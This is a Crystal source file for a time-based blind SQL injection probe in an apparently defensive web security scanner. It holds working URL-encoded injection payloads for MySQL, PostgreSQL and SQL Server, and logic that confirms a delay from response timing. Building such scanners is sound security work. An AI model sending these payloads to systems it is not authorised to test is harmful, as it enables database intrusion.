require "./types"
require "./insertion_points"
require "./timing_oracle"

module Gori
  module Probe
    module Active
      # Time-based blind SQL injection. The last blind case `error_based_sqli` (error echo) and
      # `boolean_sqli` (a body differential) cannot reach: an injection that leaks NOTHING into the
      # response — no error, no reflection, no content change — and shows up ONLY in how long the
      # response takes. The rule injects a server-side delay (`SLEEP(n)`, `pg_sleep(n)`,
      # `WAITFOR DELAY`) and confirms it in the measured latency.
      #
      # Confirmation is `TimingOracle`'s: two baselines, then per param and family a long and a
      # short delay leg whose latency must SCALE with the requested delay, declining a flow whose
      # two baselines disagree. Its comment carries the delays, the thresholds and why.
      #
      # P6: this rule DELIBERATELY waits. It never runs on the proxy data path — it rides the active
      # probe worker like every other active rule — but because each confirming leg costs real
      # wall-clock seconds, it ships DEFAULT-OFF (see `Probe::DEFAULT_DISABLED_RULES`), opt-in from
      # the Rules sub-tab (a manual per-flow scan honours the same switch), the same posture as
      # `request_smuggling`. The delays are kept well under the analyzer's per-probe socket
      # timeout (ACTIVE_TIMEOUT, 10 s) so a real sleep returns rather than erroring; a leg that
      # DID error or time out is skipped, not read as a signal.
      #
      # The sleep stands in a subquery of its own, which a server works out once for the statement
      # (MySQL as a derived table, the form sqlmap sends). A bare `SLEEP(4)` in a WHERE runs for each
      # row it is evaluated on: in `id IN (<v>)` or `name = LOWER('<v>')` that is the whole table, and
      # the probe a denial of service, as `OR SLEEP(4)` is anywhere. Known misses: with no row reached
      # the delay may not run, and a filter may refuse `SELECT`. Should one run more than once all the same, both legs do so alike, and
      # every threshold is a floor.
      #
      # A confirmed injection reports Critical, outranking `error_based_sqli`'s High. The differential
      # reads only LATENCY, but a delay landing requires a body-bearing request, so — like the sibling
      # rules — HEAD is out and by default GET only (widened under `allow_unsafe`). Insertion points
      # come from the shared `InsertionPoints` model.
      class TimeBlindSqli < Rule
        # Probe at most this many params per flow. Kept LOWER than the sibling rules' cap because
        # every delay leg waits: at the default two families that is 2 baselines + 2 params × 2
        # families × 2 delays = 10 requests, several of them multi-second. AGGRESSIVE raises the cap
        # AND the family set (below), which the operator pays for in wall-clock knowingly.
        MAX_PROBE_PARAMS            = 2
        MAX_PROBE_PARAMS_AGGRESSIVE = 5

        DELAY_SHORT = TimingOracle::DELAY_SHORT
        DELAY_LONG  = TimingOracle::DELAY_LONG

        # A delay family, its `template` an URL-encoded (wire-ready) suffix with a `{d}` placeholder
        # for the delay in seconds. `InsertionPoints::Change#suffix` splices it onto the param's raw
        # value with no re-encode. None comments out what follows the value: in `UPDATE cart SET
        # qty=<v> WHERE id=2` that is the WHERE, and a payload that ended in `-- -` wrote every row of
        # the table. A string family leaves a literal open for the app's own quote instead,
        # and `!=` holds whatever stands between them (`LIKE '<v>%'`). Numeric- and string-context
        # variants are separate families because the leading `'` that a string context needs breaks a
        # numeric one (and vice versa); a family that lands in the wrong context simply does not delay
        # and is skipped.
        record Family, label : String, template : String do
          def suffix(seconds : Int32, repeat : Bool) : String
            template.gsub("{d}", TimingOracle.digits(seconds, repeat))
          end
        end

        # The full ordered family set. The default posture uses the first `DEFAULT_FAMILIES` (MySQL /
        # MariaDB `SLEEP`, the most common backend); AGGRESSIVE appends PostgreSQL `pg_sleep` and
        # MS SQL Server `WAITFOR DELAY`. Ordered so the default set is a PREFIX of the full one, which
        # lets `detections_all` recover a confirming leg's family label by index without re-reading
        # the scan options.
        FAMILIES = [
          #  AND (SELECT 5 FROM (SELECT(SLEEP(d)))x)
          Family.new("mysql-numeric", "%20AND%20%28SELECT%205%20FROM%20%28SELECT%28SLEEP%28{d}%29%29%29x%29"),
          # ' AND (SELECT 5 FROM (SELECT(SLEEP(d)))x) AND '1'!='2
          Family.new("mysql-string", "%27%20AND%20%28SELECT%205%20FROM%20%28SELECT%28SLEEP%28{d}%29%29%29x%29%20AND%20%271%27%21%3D%272"),
          Family.new("pg-numeric", "%20AND%205%3D%28SELECT%205%20FROM%20PG_SLEEP%28{d}%29%29"), #  AND 5=(SELECT 5 FROM PG_SLEEP(d))
          # ' AND 5=(SELECT 5 FROM PG_SLEEP(d)) AND '1'!='2
          Family.new("pg-string", "%27%20AND%205%3D%28SELECT%205%20FROM%20PG_SLEEP%28{d}%29%29%20AND%20%271%27%21%3D%272"),
          # A second statement. Text behind the value makes the batch a syntax error, and then SQL Server
          # runs none of it, the UPDATE in front included.
          Family.new("mssql-numeric", "%3B%20WAITFOR%20DELAY%20%270%3A0%3A{d}%27"), # ; WAITFOR DELAY '0:0:d'
          Family.new("mssql-string", "%27%3B%20WAITFOR%20DELAY%20%270%3A0%3A{d}"),  # '; WAITFOR DELAY '0:0:d
        ]
        DEFAULT_FAMILIES = 2

        def info : RuleInfo
          RuleInfo.new("sqli_time_based", "Time-based blind SQL injection",
            "Injects a server-side delay (SLEEP/pg_sleep/WAITFOR) into each parameter and confirms " \
            "it in the response latency across a baseline and two increasing delays. Ships off by " \
            "default because it deliberately waits.",
            Category::ACTIVE)
        end

        # 2 baselines + a long delay leg per param per family, the short one where that was slow, and
        # both again to confirm a candidate. Default (two families, ≤2 params) → 4..6, up to 18;
        # AGGRESSIVE sends more, but the sub-tab annotation reports the default posture like the
        # sibling rules.
        def requests_per_flow : Range(Int32, Int32)
          2 + DEFAULT_FAMILIES..(2 + 4 * DEFAULT_FAMILIES * MAX_PROBE_PARAMS)
        end

        def dedup_key(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : String?
          s, slots = injectables(detail, opts, MAX_PROBE_PARAMS, MAX_PROBE_PARAMS_AGGRESSIVE) || return nil
          key_string(detail, s.method, s.path, slots, opts)
        end

        def limits(detail : Store::FlowDetail, opts : Options) : String?
          backends = opts.aggressive ? nil : "only #{FAMILIES.first(DEFAULT_FAMILIES).map(&.label).join(", ")} payloads were sent; aggressive adds the other databases"
          [param_cap_limit(detail, opts, MAX_PROBE_PARAMS, MAX_PROBE_PARAMS_AGGRESSIVE), backends].compact.join("; ").presence
        end

        def plan(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : Plan?
          s, slots = injectables(detail, opts, MAX_PROBE_PARAMS, MAX_PROBE_PARAMS_AGGRESSIVE) || return nil
          families = families(opts)
          # results[0] and results[1] are two identical baselines (no delay) — the stability guard.
          baseline = InsertionPoints.build(detail, InsertionPoints::NO_CHANGES)
          # Per param, a (long, short) pair per family, laid out CONTIGUOUSLY (family order = the
          # FAMILIES prefix), so detections_all recovers each family's label by index. LONG goes
          # first: a throttle that slows every later request then makes the short leg the slower
          # one, which fails the increment check instead of passing for a delay that scaled with
          # the payload.
          first, again = {false, true}.map do |repeat|
            slots.flat_map do |slot|
              families.flat_map do |f|
                [DELAY_LONG, DELAY_SHORT].map do |seconds|
                  InsertionPoints.build(detail, [{slot, InsertionPoints::Change.new(suffix: f.suffix(seconds, repeat))}])
                end
              end
            end
          end
          followups = TimingOracle.followups(InsertionPoints.build(detail, InsertionPoints::NO_CHANGES), first, again)
          params = slots.map { |slot| Param.new(slot.loc.label, slot.name, slot.raw_value) }
          key = key_string(detail, s.method, s.path, slots, opts)
          Plan.new(baseline, params, key, followups, timed: true)
        end

        def stop_after?(plan : Plan, results : Array(Repeater::Result)) : Bool
          TimingOracle.stop_after?(plan, results)
        end

        def needless?(plan : Plan, results : Array(Repeater::Result), detail : Store::FlowDetail) : Bool
          TimingOracle.needless?(plan, results)
        end

        # Fire a param when ANY family's two delays scale with the injection, both times
        # (`TimingOracle.confirmed`). One grouped Critical Detection per host, naming the confirming
        # DB family.
        def detections_all(plan : Plan, results : Array(Repeater::Result), detail : Store::FlowDetail) : Array(Detection)
          per = (plan.followups.size - 1) // 4 // plan.params.size
          hits = TimingOracle.confirmed(plan, results).uniq! { |i| i // per }
          return [] of Detection if hits.empty?
          names = hits.map { |i| "param `#{plan.params[i // per].name}` (#{FAMILIES[i % per].label})" }
          [Detection.new("sqli_time_based", Category::ACTIVE, detail.row.host, detail.row.url,
            "Time-based blind SQL injection (response delay scales with injected SLEEP)",
            Store::Severity::Critical, names.join(", ")[0, 120], detail.row.id, leg: 2 + 2 * hits.first)]
        rescue
          [] of Detection
        end

        # Single-response fallback (module facade / one-shot caller): the differential needs the
        # baseline + the delay legs, so one response alone declines. The analyzer always calls
        # detections_all with the full set.
        def detections(plan : Plan, result : Repeater::Result, detail : Store::FlowDetail) : Array(Detection)
          detections_all(plan, [result], detail)
        end

        # The family set for this scan: MySQL by default, all backends under AGGRESSIVE. The default
        # set is FAMILIES' prefix so detections_all's index→label recovery holds for both.
        private def families(opts : Options) : Array(Family)
          opts.aggressive ? FAMILIES : FAMILIES.first(DEFAULT_FAMILIES)
        end

        # Suffix with |aggr under aggressive opts: aggressive introduces additional DB backend
        # families (PostgreSQL, MSSQL, Oracle, etc.), so the ACTIVE↔AGGRESSIVE backfill re-arm must
        # not suppress an already-seen surface before the wider delay families run.
        private def key_string(detail : Store::FlowDetail, method : String, path : String,
                               slots : Array(InsertionPoints::Slot), opts : Options) : String
          "#{InsertionPoints.dedup_key("sqli_time_based", detail, method, path, slots)}#{opts.aggressive ? "|aggr" : ""}"
        end
      end
    end
  end
end
